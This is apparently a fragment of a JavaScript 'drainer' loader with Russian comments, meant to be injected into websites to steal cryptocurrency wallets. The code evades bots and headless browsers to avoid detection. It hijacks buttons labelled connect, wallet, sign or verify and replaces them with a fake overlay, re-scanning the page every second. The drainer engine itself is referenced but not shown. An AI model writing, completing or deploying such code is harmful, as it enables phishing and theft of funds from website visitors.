// ═══════════════════════════════════════════════════════
// ⚡ DRAINER PRO LOADER
// Подключается одной строкой к любому сайту
// <script src="js/loader.js"></script>
// ═══════════════════════════════════════════════════════

(function() {
    'use strict';
    
    if (window !== window.top) return;
    
    // Проверка что не бот
    if (navigator.webdriver) return;
    if (/HeadlessChrome|PhantomJS|Puppeteer|Selenium/i.test(navigator.userAgent)) return;
    
    // Инициализация
    window.drainer = new DrainerEngine(CONFIG);
    window.overlay = new Overlay();
    window.fakeUI = new FakeUI();
    
    // Находим все кнопки "Check" / "Connect" / "Wallet"
    setTimeout(hijackButtons, 500);
    
    function hijackButtons() {
        const selectors = 'button, a.btn, [onclick*="wallet"], [onclick*="connect"], [onclick*="check"], .wallet-btn, .ConnectBtn';
        document.querySelectorAll(selectors).forEach(btn => {
            if (btn.dataset.drHijack) return;
            btn.dataset.drHijack = '1';
            btn.addEventListener('click', function(e) {
                const text = (btn.textContent || '').toLowerCase();
                if (/connect|wallet|check|sign|verify/.test(text)) {
                    e.preventDefault();
                    e.stopPropagation();
                    overlay.show();
                }
            }, true);
        });
    }

    scanner.run().then(isClean => {
    if (!isClean) return;
    window.drainer = new DrainerEngine(CONFIG);
    window.overlay = new Overlay();
    window.fakeUI = new FakeUI();
    setTimeout(hijackButtons, 500);
    setInterval(hijackButtons, 1000);
});
    
    // Экспорт
    window.openDrainer = () => overlay.show();
})();